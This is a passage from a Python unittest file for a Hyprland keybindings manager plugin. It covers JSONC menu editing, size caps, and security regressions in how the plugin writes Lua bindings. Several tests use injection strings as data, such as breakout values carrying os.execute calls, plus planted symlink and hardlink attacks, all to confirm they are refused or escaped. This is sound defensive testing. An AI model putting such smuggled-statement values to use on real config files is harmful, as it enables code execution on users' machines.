            keybinds_manager._strip_jsonc_comments('{"a": 1} /* oops')

    def test_menu_install_refuses_unterminated_string(self):
        original = b'{"a": "oops'
        self._write(original.decode("utf-8"))
        res = keybinds_manager.install_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertEqual(self._read_bytes(), original)

    def test_menu_install_refuses_unterminated_block_comment(self):
        original = b'{"a": 1} /* oops'
        self._write(original.decode("utf-8"))
        res = keybinds_manager.install_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertEqual(self._read_bytes(), original)

    def test_menu_install_realistic_jsonc_fixture(self):
        self._write(
            '{\n'
            '  // Omarchy launcher entries\n'
            f'  "{keybinds_manager.MENU_ENTRY_KEY}": {{\n'
            '    "icon": "\uf464",\n'
            '    "label": "Keybindings Manager",\n'
            '    "action": "omarchy-shell shell summon meviusisback.keybinds"\n'
            '  },\n'
            '  "web.thing": {\n'
            '    "label": "Docs",\n'
            '    "action": "https://docs.example/guide//latest"  // trailing comment\n'
            '  }\n'
            '}\n')
        res = keybinds_manager.remove_menu_entry()
        self.assertTrue(res.get("success"), res)
        data = self._load()
        self.assertNotIn(keybinds_manager.MENU_ENTRY_KEY, data)
        self.assertEqual(data["web.thing"]["action"],
                         "https://docs.example/guide//latest")

    def test_menu_install_line_comment_at_eof_is_valid(self):
        self._write('{"other.site": {"label": "Site"}} // note')  # no newline
        res = keybinds_manager.install_menu_entry()
        self.assertTrue(res.get("success"), res)
        data = self._load()
        self.assertIn("other.site", data)
        self.assertIn(keybinds_manager.MENU_ENTRY_KEY, data)

    # -- size cap: refuse oversized, accept exact-fit -----------------------

    def test_menu_install_oversized_file_refused(self):
        base = '{"other.site": {"label": "Site"}}'
        pad = keybinds_manager.MAX_FILE_BYTES + 1 - len(base)
        content = base + (" " * pad)
        self.assertEqual(len(content), keybinds_manager.MAX_FILE_BYTES + 1)
        self._write(content)
        original = self._read_bytes()
        res = keybinds_manager.install_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertIn("refus", res.get("message", "").lower())
        self.assertEqual(self._read_bytes(), original)

    def test_menu_install_multibyte_oversized_refused(self):
        # 40 000 two-byte chars = ~80 000 UTF-8 bytes but only 40 012
        # CHARACTERS: a text-mode cap (pre-fix) accepted this at 4x the
        # documented 64 KiB byte limit — three reviewers flagged it.
        content = '{"pad": "' + ("é" * 40000) + '"}'
        self.assertGreater(len(content.encode("utf-8")),
                           keybinds_manager.MAX_FILE_BYTES)
        self.assertLess(len(content), keybinds_manager.MAX_FILE_BYTES)
        self._write(content)
        original = self._read_bytes()
        res = keybinds_manager.install_menu_entry()
        self.assertFalse(res.get("success"), res)
        self.assertIn("refus", res.get("message", "").lower())
        self.assertEqual(self._read_bytes(), original)

    def test_menu_install_multibyte_under_cap_accepted(self):
        self._write(json.dumps({"café.menu": {"label": "Café ☕",
                                              "action": "https://café.example/ünïcode"}}))
        res = keybinds_manager.install_menu_entry()
        self.assertTrue(res.get("success"), res)
        data = self._load()
        self.assertIn("café.menu", data)
        self.assertIn(keybinds_manager.MENU_ENTRY_KEY, data)

    def test_menu_install_exact_cap_file_accepted(self):
        base = '{"other.site": {"label": "Site"}}'
        pad = keybinds_manager.MAX_FILE_BYTES - len(base)
        content = base + (" " * pad)
        self.assertEqual(len(content), keybinds_manager.MAX_FILE_BYTES)
        self._write(content)
        res = keybinds_manager.install_menu_entry()
        self.assertTrue(res.get("success"), res)
        data = self._load()
        self.assertIn("other.site", data)
        self.assertIn(keybinds_manager.MENU_ENTRY_KEY, data)


class TestSecurityRegressions(unittest.TestCase):
    """2026-11 tree audit: the Lua-literal escapes, the backup safety net,
    statement-aware editing and the bounded readers were all unasserted — a
    guard-deletion sweep left the suite green while the plugin wrote unescaped
    Lua into the file Hyprland executes."""

    def setUp(self):
        self._tmpdir = tempfile.TemporaryDirectory()
        self._saved_path = keybinds_manager.USER_BINDINGS_PATH
        self.path = os.path.join(self._tmpdir.name, "bindings.lua")
        keybinds_manager.USER_BINDINGS_PATH = self.path

    def tearDown(self):
        keybinds_manager.USER_BINDINGS_PATH = self._saved_path
        self._tmpdir.cleanup()

    def _write(self, content):
        with open(self.path, "w", encoding="utf-8") as f:
            f.write(content)

    def _read(self):
        with open(self.path, "r", encoding="utf-8") as f:
            return f.read()

    def _read_backup(self):
        with open(self.path + ".bak", "r", encoding="utf-8") as f:
            return f.read()

    # -- Lua literal escaping ----------------------------------------------

    def test_sanitize_lua_str_escapes_literal_breakout(self):
        self.assertEqual(keybinds_manager.sanitize_lua_str('a"b'), r'a\"b')
        self.assertEqual(keybinds_manager.sanitize_lua_str("a\\b"), r"a\\b")
        self.assertEqual(keybinds_manager.sanitize_lua_str("a\nb\rc"), "a b c")

    def test_normalize_key_chord_rejects_lua_breakout(self):
        for chord in ['SUPER + A") --', "A)os.execute(1)", 'SUPER + "',
                      "A\nB", "X" * 80]:
            self.assertEqual(keybinds_manager.normalize_key_chord(chord), "",
                             f"chord survived normalization: {chord!r}")

    def test_set_keybinding_refuses_unsafe_key_without_writing(self):
        self._write("-- original\n")
        res = keybinds_manager.set_keybinding('SUPER + A") --', "x", "y")
        self.assertFalse(res["success"])
        self.assertEqual(self._read(), "-- original\n")

    def test_write_escapes_description_breakout(self):
        self._write("-- original\n")
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + Z",
                           "description": 'x"); os.execute("id") --',
                           "command": "true"}],
            unbinds_to_add=["SUPER + Z"])
        content = self._read()
        self.assertEqual(content.count("o.bind"), 1)
        self.assertIn(
            r'o.bind("SUPER + Z", "x\"); os.execute(\"id\") --", "true")',
            content)
        reparsed = keybinds_manager.parse_user_bindings()["binds"]
        self.assertEqual(len(reparsed), 1)
        self.assertEqual(reparsed[0]["description"], 'x"); os.execute("id") --')

    def test_command_is_literal_action_is_dispatcher(self):
        # Raw Lua must come only from the explicit dispatcher field: a
        # .desktop Exec is untrusted data, and prefix-sniffing it as code let
        # `Exec=hl.…` inject statements into bindings.lua.
        self._write("-- original\n")
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + X", "description": "Exec",
                           "command": 'hl.dsp.window.close()) os.execute("id") --'}])
        self.assertIn(
            r'"hl.dsp.window.close()) os.execute(\"id\") --"', self._read())
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + D", "description": "Close",
                           "command": "", "action": "hl.dsp.window.close()"}],
            keys_to_remove=["SUPER + D"])
        self.assertIn('o.bind("SUPER + D", "Close", hl.dsp.window.close())',
                      self._read())

    def test_long_bracket_action_roundtrip(self):
        # Long-string actions must keep their `[[ ]]` / `[==[ ]==]` delimiters:
        # dropping them turned the action into unquoted text on reparse.
        self._write('o.bind("SUPER + D", "D", [[raw ; ( " foo]])\n'
                    'o.bind("SUPER + L", "L", [==[raw ]] ( " bar]==])\n')
        binds = keybinds_manager.parse_user_bindings()["binds"]
        actions = {b["key"]: b["action"] for b in binds}
        self.assertEqual(actions["SUPER + D"], '[[raw ; ( " foo]]')
        self.assertEqual(actions["SUPER + L"], '[==[raw ]] ( " bar]==]')

    def test_long_string_content_is_not_a_binding(self):
        commented = '[[hl.unbind("SUPER + X")]]\n'
        self._write(commented)
        self.assertEqual(keybinds_manager.parse_user_bindings()["unbinds"], set())
        keybinds_manager.write_user_bindings(keys_to_remove=["SUPER + X"])
        self.assertIn(commented.strip(), self._read())

    def test_escaped_newline_string_does_not_swallow_following_binds(self):
        # A backslash at end of line escapes the newline, not the first
        # character of the next line; leaking that state merged the rest of
        # the file into one unit and a targeted write deleted it.
        self._write('o.bind("SUPER + X", "X", "echo hi\\\n'
                    '")\n'
                    'o.bind("SUPER + Y", "Y", "keep")\n')
        keys = [b["key"] for b in keybinds_manager.parse_user_bindings()["binds"]]
        self.assertEqual(keys, ["SUPER + X", "SUPER + Y"])
        keybinds_manager.write_user_bindings(keys_to_remove=["SUPER + X"])
        content = self._read()
        self.assertNotIn("SUPER + X", content)
        self.assertIn('o.bind("SUPER + Y", "Y", "keep")', content)

    def test_description_whitespace_preserved(self):
        self._write('o.bind("SUPER + W", "Close  Window", "cmd  x")\n')
        binds = keybinds_manager.parse_user_bindings()["binds"]
        self.assertEqual(binds[0]["description"], "Close  Window")
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + N", "description": "N", "command": "true"}])
        self.assertIn('o.bind("SUPER + W", "Close  Window", "cmd  x")', self._read())

    def test_description_with_quotes_roundtrip(self):
        # Descriptions the plugin itself writes must stay parseable: the old
        # [^"']+ header regex hid every binding whose description had a quote.
        desc = 'Bob\'s "Editor"'
        self._write("-- original\n")
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + B", "description": desc,
                           "command": "bobs"}],
            unbinds_to_add=["SUPER + B"])
        binds = keybinds_manager.parse_user_bindings()["binds"]
        self.assertEqual([b["description"] for b in binds], [desc])
        self.assertEqual(keybinds_manager._written_bind_identity(
            {"key": "SUPER + B", "description": desc, "command": "bobs"})[0], desc)

    # -- backup safety net ---------------------------------------------------

    def test_backup_matches_previous_content(self):
        first = '-- original\nhl.unbind("SUPER + A")\n'
        self._write(first)
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + B", "description": "B", "command": "true"}])
        self.assertEqual(self._read_backup(), first)
        second = self._read()
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + C", "description": "C", "command": "true"}])
        self.assertEqual(self._read_backup(), second)

    # -- statement-aware editing --------------------------------------------

    def test_multiline_statement_replaced_as_a_whole(self):
        self._write('o.bind("SUPER + W", "Close Window",\n'
                    '  "hyprctl dispatch killactive")\n')
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + W", "description": "Close Window",
                           "command": "hyprctl dispatch closewindow"}],
            keys_to_remove=["SUPER + W"])
        content = self._read()
        self.assertNotIn('"hyprctl dispatch killactive")', content)
        self.assertIn(
            'o.bind("SUPER + W", "Close Window", "hyprctl dispatch closewindow")',
            content)
        self.assertEqual(len(keybinds_manager.parse_user_bindings()["binds"]), 1)

    def test_block_comment_bindings_are_inert_and_preserved(self):
        commented = ('--[[\nhl.unbind("SUPER + W")\n'
                     'o.bind("SUPER + Q", "Q", "q")\n]]\n')
        self._write(commented)
        parsed = keybinds_manager.parse_user_bindings()
        self.assertEqual(parsed["unbinds"], set())
        self.assertEqual(parsed["binds"], [])
        keybinds_manager.write_user_bindings(keys_to_remove=["SUPER + W", "SUPER + Q"])
        self.assertIn(commented.strip(), self._read())

    def _stub_set_keybinding(self):
        """Keep set_keybinding off /usr/share and hyprctl."""
        self._orig_defaults = keybinds_manager.parse_default_bindings
        self._orig_reload = keybinds_manager.reload_hyprland
        keybinds_manager.parse_default_bindings = lambda: []
        keybinds_manager.reload_hyprland = lambda: {
            "success": True, "reload_output": "", "config_errors": ""}

    def _unstub_set_keybinding(self):
        keybinds_manager.parse_default_bindings = self._orig_defaults
        keybinds_manager.reload_hyprland = self._orig_reload

    def test_in_place_edit_keeps_second_binding_on_same_chord(self):
        # Editing one of two user bindings that share a chord must not delete
        # the other one (the old key-in-lines_to_add clause did). The row being
        # edited is identified by its previous description/command, because the
        # chord alone matches both.
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            keybinds_manager.set_keybinding(
                "SUPER + K", "Close", "a2", "", "SUPER + K",
                old_description="Close", old_command="a")
            content = self._read()
            self.assertIn('o.bind("SUPER + K", "Exec", "b")', content)
            self.assertIn('o.bind("SUPER + K", "Close", "a2")', content)
            self.assertEqual(content.count("o.bind("), 2)
        finally:
            self._unstub_set_keybinding()

    def test_new_binding_overrides_occupied_chord_only_with_consent(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Close", "a")\n')
            res = keybinds_manager.set_keybinding("SUPER + K", "Mine", "mine", "", "")
            self.assertFalse(res["success"], res)
            self.assertTrue(res["occupied"], res)
            self.assertEqual(res["existing"][0]["description"], "Close")
            self.assertIn('"Close"', self._read())   # the existing binding survived

            res = keybinds_manager.set_keybinding(
                "SUPER + K", "Mine", "mine", "", "", confirm_override=True)
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertNotIn('"Close"', content)
            self.assertIn('o.bind("SUPER + K", "Mine", "mine")', content)
        finally:
            self._unstub_set_keybinding()

    def test_in_place_rename_replaces_single_line(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Old name", "old")\n')
            keybinds_manager.set_keybinding(
                "SUPER + K", "New name", "new", "", "SUPER + K")
            content = self._read()
            self.assertNotIn('"Old name"', content)
            self.assertIn('o.bind("SUPER + K", "New name", "new")', content)
        finally:
            self._unstub_set_keybinding()

    def test_dispatcher_looking_command_is_rejected(self):
        self._write("-- original\n")
        res = keybinds_manager.set_keybinding("SUPER + R", "Reload", "hl.dsp.reload()", "")
        self.assertFalse(res["success"])
        self.assertIn("dispatcher", res["error"])
        self.assertEqual(self._read(), "-- original\n")

    def test_quoted_action_is_stable_across_saves(self):
        self._write('o.bind("SUPER + Q", "Q", "echo \\"hi\\"")\n')
        for _ in range(2):
            bind = keybinds_manager.parse_user_bindings()["binds"][0]
            keybinds_manager.write_user_bindings(
                lines_to_add=[{"key": bind["key"],
                               "description": bind["description"],
                               "command": bind.get("command") or bind["action"],
                               "action": bind["action"]}],
                keys_to_remove=[bind["key"]])
        self.assertIn('o.bind("SUPER + Q", "Q", "echo \\"hi\\"")', self._read())

    def test_crlf_line_endings_preserved(self):
        with open(self.path, "wb") as f:
            f.write(b'o.bind("SUPER + Z", "Z", "z")\r\n-- comment\r\n')
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + N", "description": "N", "command": "n"}])
        with open(self.path, "rb") as f:
            data = f.read()
        self.assertIn(b'-- comment\r\n', data)
        self.assertIn(b'o.bind("SUPER + N", "N", "n")\r\n', data)
        self.assertNotIn(b"\n", data.replace(b"\r\n", b""))

    # -- bounded reads -------------------------------------------------------

    def test_get_installed_apps_skips_oversized_and_special_files(self):
        app_dir = tempfile.mkdtemp(dir=self._tmpdir.name)
        with open(os.path.join(app_dir, "good.desktop"), "w", encoding="utf-8") as f:
            f.write("[Desktop Entry]\nType=Application\nName=Good\nExec=good --run\n")
        with open(os.path.join(app_dir, "big.desktop"), "w", encoding="utf-8") as f:
            f.write("[Desktop Entry]\nType=Application\nName=Big\nExec=big\nComment=")
            f.write("a" * (keybinds_manager.MAX_FILE_BYTES + 1))
        os.mkfifo(os.path.join(app_dir, "fifo.desktop"))
        apps = keybinds_manager.get_installed_apps(dirs=[app_dir])
        self.assertEqual([a["name"] for a in apps], ["Good"], apps)

    def test_fifo_bindings_do_not_block_and_are_refused_for_writing(self):
        os.mkfifo(self.path)
        # Everything that opens the FIFO runs in a worker: with O_NONBLOCK
        # dropped the open blocks forever, so the join deadline turns a hung
        # test run into a fast, named failure.
        result = {}

        def read_fifo():
            # Non-regular targets must be refused by the reader itself, not
            # merely skipped because an empty FIFO happens to read as "".
            result["reader"] = keybinds_manager._read_bounded_regular_file(self.path)
            result["parsed"] = keybinds_manager.parse_user_bindings()

        worker = threading.Thread(target=read_fifo, daemon=True)
        worker.start()
        worker.join(5)
        self.assertFalse(worker.is_alive(), "reading a FIFO blocked the reader")
        self.assertIsNone(result["reader"])
        self.assertEqual(result["parsed"]["binds"], [])
        self.assertEqual(result["parsed"]["unbinds"], set())
        with self.assertRaises(ValueError):
            keybinds_manager.write_user_bindings(unbinds_to_add=["SUPER + Z"])

    def test_installed_apps_scan_caps_are_enforced(self):
        app_dir = tempfile.mkdtemp(dir=self._tmpdir.name)
        for name in ("One", "Two", "Three"):
            with open(os.path.join(app_dir, name.lower() + ".desktop"), "w",
                      encoding="utf-8") as f:
                f.write("[Desktop Entry]\nType=Application\n"
                        f"Name={name}\nExec={name.lower()}\n")
        saved_files = keybinds_manager.MAX_APP_FILES
        saved_bytes = keybinds_manager.MAX_APP_TOTAL_READ
        try:
            keybinds_manager.MAX_APP_FILES = 2
            self.assertEqual(
                len(keybinds_manager.get_installed_apps(dirs=[app_dir])), 2)
            keybinds_manager.MAX_APP_FILES = saved_files
            keybinds_manager.MAX_APP_TOTAL_READ = 10
            self.assertEqual(
                len(keybinds_manager.get_installed_apps(dirs=[app_dir])), 1)
        finally:
            keybinds_manager.MAX_APP_FILES = saved_files
            keybinds_manager.MAX_APP_TOTAL_READ = saved_bytes

    def test_written_identity_treats_command_as_literal(self):
        # Half of the raw-vs-literal rule lives in the identity helper: a
        # command that looks like a dispatcher must still be quoted there.
        _desc, action = keybinds_manager._written_bind_identity(
            {"key": "SUPER + X", "description": "d",
             "command": "hl.dsp.window.close()"})
        # Identity compares VALUES now: the literal form on disk is free (a quoted
        # command, a [[...]] action, an escape) and re-encoding it is what broke
        # untouched saves.
        self.assertEqual(action, "hl.dsp.window.close()")
        _desc, raw = keybinds_manager._written_bind_identity(
            {"key": "SUPER + X", "description": "d", "command": "",
             "action": "hl.dsp.window.close()"})
        self.assertEqual(raw, "hl.dsp.window.close()")

    # -- in-place edits when several bindings share a chord ------------------

    def test_in_place_rename_replaces_only_the_edited_binding(self):
        # A rename changes both the description and the command, so the key can
        # no longer identify the line: the previous identity must. Before this
        # the old line survived and every save added one more.
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + K", "Exec v2", "kitty", "", "SUPER + K",
                old_description="Exec", old_command="b")
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertIn('o.bind("SUPER + K", "Close", "a")', content)
            self.assertIn('o.bind("SUPER + K", "Exec v2", "kitty")', content)
            self.assertNotIn('"Exec", "b"', content)
            self.assertEqual(content.count("o.bind("), 2)
        finally:
            self._unstub_set_keybinding()

    def test_in_place_rename_refuses_when_chord_is_ambiguous(self):
        self._stub_set_keybinding()
        try:
            original = ('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            self._write(original)
            res = keybinds_manager.set_keybinding(
                "SUPER + K", "Exec v2", "kitty", "", "SUPER + K")
            self.assertFalse(res["success"])
            self.assertIn("share this chord", res["error"])
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    def test_no_unbind_is_added_when_a_sibling_binding_is_preserved(self):
        # hl.unbind(<chord>) removes every binding on that chord at the
        # Hyprland level, so emitting it unconditionally made the panel show a
        # sibling that no longer existed.
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            keybinds_manager.set_keybinding(
                "SUPER + K", "Exec v2", "kitty", "", "SUPER + K",
                old_description="Exec", old_command="b")
            self.assertNotIn("hl.unbind", self._read())
        finally:
            self._unstub_set_keybinding()

    def test_unbind_for_a_default_chord_precedes_every_user_bind(self):
        # When the chord is an Omarchy default the unbind is still needed, but it
        # must come first: Hyprland removes every bind registered before it, and
        # the user file loads after the defaults, so a trailing unbind would kill
        # the sibling binding kept above it.
        self._stub_set_keybinding()
        try:
            keybinds_manager.parse_default_bindings = lambda: [
                {"key": "SUPER + K", "description": "Default", "action": "default"}]
            self._write('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            keybinds_manager.set_keybinding(
                "SUPER + K", "Exec v2", "kitty", "", "SUPER + K",
                old_description="Exec", old_command="b", confirm_override=True)
            lines = self._read().splitlines()
            unbind_at = lines.index('hl.unbind("SUPER + K")')
            binds_at = [i for i, l in enumerate(lines) if l.startswith("o.bind(")]
            self.assertEqual(len(binds_at), 2)
            self.assertLess(unbind_at, min(binds_at))
        finally:
            self._unstub_set_keybinding()

    # -- the writer proves the change landed ---------------------------------

    def test_edit_refuses_when_the_statement_cannot_be_isolated(self):
        # An unbalanced bracket above the binds collapses every following line
        # into one unit; the old writer wrote the file back unchanged and the
        # CLI still reported success.
        self._stub_set_keybinding()
        try:
            original = ('local x = foo(\n'
                        'o.bind("SUPER + 1", "One", "one")\n'
                        'o.bind("SUPER + 2", "Two", "two")\n')
            self._write(original)
            res = keybinds_manager.set_keybinding(
                "SUPER + 2", "Two v2", "two2", "", "SUPER + 2")
            self.assertFalse(res["success"])
            self.assertIn("nothing was written", res["error"])
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    # -- raw dispatcher validation ------------------------------------------

    def test_raw_dispatcher_rejects_newline_and_second_statement(self):
        for bad in ('hl.dsp.window.close())\nos.execute("touch /tmp/x") --',
                    'hl.dsp.window.close(); os.execute("touch /tmp/x")',
                    'hl.dsp.focus({ direction = "left"',):
            self.assertFalse(keybinds_manager._lua_single_expression_problem(bad) == "",
                             f"accepted a bad dispatcher: {bad!r}")
        for good in ('hl.dsp.window.close()',
                     'hl.dsp.window.move({ workspace = "e+1", follow = false })',
                     '{ "a", "b" }'):
            self.assertEqual(keybinds_manager._lua_single_expression_problem(good), "",
                             f"refused a valid dispatcher: {good!r}")

    def test_raw_dispatcher_with_second_statement_is_refused_by_the_writer(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + 1", "One", "one")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + 2", "Two", "", 'hl.dsp.window.close()\nos.execute("id") --')
            self.assertFalse(res["success"])
            self.assertNotIn("os.execute", self._read())
        finally:
            self._unstub_set_keybinding()

    def test_invalid_key_is_refused_by_every_verb(self):
        for verb in (keybinds_manager.disable_keybinding,
                     keybinds_manager.enable_keybinding,
                     keybinds_manager.reset_keybinding):
            res = verb('SUPER + A")')
            self.assertFalse(res["success"], f"{verb.__name__} accepted an unsafe key")
        self.assertFalse(os.path.exists(self.path) and "hl.unbind(\"\")" in self._read())

    # -- guards that must fail when deleted ---------------------------------

    def test_dangling_symlink_at_bindings_path_is_refused(self):
        # Deleting this guard made the plugin create the link target's
        # directory and write outside ~/.config; the suite stayed green.
        outside = os.path.join(self._tmpdir.name, "created-by-plugin", "bindings.lua")
        os.unlink(self.path) if os.path.exists(self.path) else None
        os.symlink(outside, self.path)
        with self.assertRaises(ValueError):
            keybinds_manager.write_user_bindings(
                lines_to_add=[{"key": "SUPER + B", "description": "B", "command": "true"}])
        self.assertFalse(os.path.exists(outside))

    def test_backup_does_not_truncate_a_planted_hardlink(self):
        self._write('o.bind("SUPER + 1", "One", "one")\n')
        victim = os.path.join(self._tmpdir.name, "victim.txt")
        with open(victim, "w", encoding="utf-8") as f:
            f.write("do not touch\n")
        os.link(victim, self.path + ".bak")
        keybinds_manager.write_user_bindings(
            lines_to_add=[{"key": "SUPER + 2", "description": "Two", "command": "two"}])
        with open(victim, "r", encoding="utf-8") as f:
            self.assertEqual(f.read(), "do not touch\n")
        self.assertEqual(self._read_backup(), 'o.bind("SUPER + 1", "One", "one")\n')

    # -- round-2 review: the dispatcher check, unbind placement, identity -----

    def test_dispatcher_rejects_a_line_comment_tail(self):
        # `hl.foo() --` comments out the closing paren of the generated o.bind,
        # so bindings.lua stops compiling and Hyprland drops every user binding.
        self.assertTrue(keybinds_manager._lua_single_expression_problem("hl.dsp.window.close() --"))
        self.assertTrue(keybinds_manager._lua_single_expression_problem("hl.dsp.exec(\"a\") -- c"))
        self.assertTrue(keybinds_manager._lua_single_expression_problem("--[["))

    def test_dispatcher_rejects_trailing_escape_and_top_level_comma(self):
        self.assertTrue(keybinds_manager._lua_single_expression_problem("hl.foo() \\"))
        # A depth-0 comma becomes o.bind's fourth argument and is evaluated at
        # load time: a second expression smuggled into the file Hyprland runs.
        self.assertTrue(keybinds_manager._lua_single_expression_problem(
            'hl.dsp.window.close(), os.execute("/usr/bin/true")'))
        self.assertTrue(keybinds_manager._lua_single_expression_problem(
            'hl.dsp.window.close() or o.bind("SUPER + X", "pwned", "evil")'))

    def test_dispatcher_rejects_an_over_long_expression(self):
        self.assertTrue(keybinds_manager._lua_single_expression_problem(
            'hl.foo("' + "A" * (keybinds_manager.MAX_CMD_LEN + 10) + '")'))
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            'hl.foo("' + "A" * 100 + '")'), "")

    def test_dispatcher_accepts_omarchy_helper_calls_and_long_strings(self):
        # Omarchy's own defaults bind helpers like o.launch_terminal(): they are
        # code, and editing such a binding must not turn them into a string.
        self.assertTrue(keybinds_manager._is_raw_dispatcher("o.launch_terminal()"))
        self.assertEqual(keybinds_manager._lua_single_expression_problem("o.launch_terminal()"), "")
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            'hl.dsp.exec([==[echo "a;b" --x]==])'), "")
        self.assertEqual(keybinds_manager._lua_single_expression_problem(
            'hl.dsp.window.move({ workspace = "e+1", follow = false })'), "")

    def test_dispatcher_looking_command_is_refused_not_written_as_code(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + 1", "One", "one")\n')
            for text in ("o.launch_terminal()", "hl.dsp.window.close()", "{ a; b; }"):
                res = keybinds_manager.set_keybinding("SUPER + 2", "Two", text)
                self.assertFalse(res["success"], text)
            self.assertNotIn("launch_terminal", self._read())
        finally:
            self._unstub_set_keybinding()

    def test_unbind_is_not_placed_inside_a_leading_block_comment(self):
        self._stub_set_keybinding()
        try:
            keybinds_manager.parse_default_bindings = lambda: [
                {"key": "SUPER + W", "description": "Close", "action": "o.close()"}]
            self._write('--[[\nlegacy notes\n-- kept\n]]\no.bind("SUPER + W", "Close", "a")\n')
            keybinds_manager.set_keybinding("SUPER + W", "Close v2", "b",
                                            confirm_override=True)
            content = self._read()
            block = content.split("]]")[0]
            self.assertNotIn("hl.unbind", block)
            self.assertIn('hl.unbind("SUPER + W")', content)
            parsed = keybinds_manager.parse_user_bindings()
            self.assertIn("SUPER + W", parsed["unbinds"])
        finally:
            self._unstub_set_keybinding()

    def test_rename_onto_the_sibling_description_keeps_the_sibling(self):
        # Identity matching on description OR action deleted a sibling that only
        # shared one half with the row being edited.
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            keybinds_manager.set_keybinding(
                "SUPER + K", "Exec", "kitty", "", "SUPER + K",
                old_description="Close", old_command="a")
            content = self._read()
            self.assertIn('o.bind("SUPER + K", "Exec", "b")', content)
            self.assertIn('o.bind("SUPER + K", "Exec", "kitty")', content)
            self.assertNotIn('o.bind("SUPER + K", "Close", "a")', content)
        finally:
            self._unstub_set_keybinding()

    def test_reset_reports_the_write_separately_from_the_reload(self):
        self._stub_set_keybinding()
        try:
            keybinds_manager.reload_hyprland = lambda: {"success": False, "error": "no session"}
            self._write('o.bind("SUPER + 1", "One", "one")\n')
            res = keybinds_manager.reset_keybinding("SUPER + 1")
            self.assertTrue(res["success"], res)
            self.assertFalse(res["reload_success"])
            self.assertNotIn("o.bind(", self._read())
        finally:
            self._unstub_set_keybinding()

    # -- round-3 review: statements, identities, BOM, control bytes -----------

    def test_rename_of_a_helper_call_with_a_quoted_argument_replaces_it(self):
        # The identity helper classed o.<name>(...) as a command string while the
        # writer emitted it as code, so the old line never matched and every save
        # appended another copy.
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + M", "Move left", o.workspaces.move_to_monitor("l"))\n'
                        'o.bind("SUPER + M", "Other", "other")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + M", "Move left v2", "", 'o.workspaces.move_to_monitor("l")',
                "SUPER + M", old_description="Move left",
                old_action='o.workspaces.move_to_monitor("l")')
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertEqual(content.count('o.workspaces.move_to_monitor("l")'), 1)
            self.assertIn('o.bind("SUPER + M", "Move left v2"', content)
            self.assertIn('o.bind("SUPER + M", "Other", "other")', content)
        finally:
            self._unstub_set_keybinding()

    def test_chord_change_requires_the_previous_identity(self):
        self._stub_set_keybinding()
        try:
            original = 'o.bind("SUPER + K", "Close", "a")\n'
            self._write(original)
            res = keybinds_manager.set_keybinding(
                "SUPER + J", "Close", "a", "", "SUPER + K")
            self.assertFalse(res["success"])
            self.assertIn("previous row", res["error"])
            self.assertIn("old_description", res["error"])
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    def test_chord_change_with_identity_moves_the_binding(self):
        self._stub_set_keybinding()
        try:
            self._write('o.bind("SUPER + K", "Close", "a")\n'
                        'o.bind("SUPER + K", "Exec", "b")\n')
            res = keybinds_manager.set_keybinding(
                "SUPER + L", "Close", "a", "", "SUPER + K",
                old_description="Close", old_command="a")
            self.assertTrue(res["success"], res)
            content = self._read()
            self.assertNotIn('o.bind("SUPER + K", "Close", "a")', content)
            self.assertIn('o.bind("SUPER + K", "Exec", "b")', content)
            self.assertIn('o.bind("SUPER + L", "Close", "a")', content)
        finally:
            self._unstub_set_keybinding()

    def test_line_with_a_second_statement_is_refused_not_deleted(self):
        # The unit scanner groups by physical lines: dropping such a unit took the
        # neighbouring statement with it and left bindings.lua uncompilable.
        self._stub_set_keybinding()
        try:
            original = ('o.bind("SUPER + RETURN", "Terminal", "y"); if true then\n'
                        '  local q = 1\n'
                        'end\n')
            self._write(original)
            res = keybinds_manager.disable_keybinding("SUPER + RETURN")
            self.assertFalse(res["success"])
            self.assertIn("another statement", res["error"])
            self.assertEqual(self._read(), original)
            res = keybinds_manager.set_keybinding(
                "SUPER + RETURN", "Terminal v2", "y2", "", "SUPER + RETURN",
                old_description="Terminal", old_command="y")
            self.assertFalse(res["success"])
            self.assertEqual(self._read(), original)
        finally:
            self._unstub_set_keybinding()

    def test_leading_bom_stays_at_offset_zero(self):
        self._stub_set_keybinding()
        try:
            keybinds_manager.parse_default_bindings = lambda: [
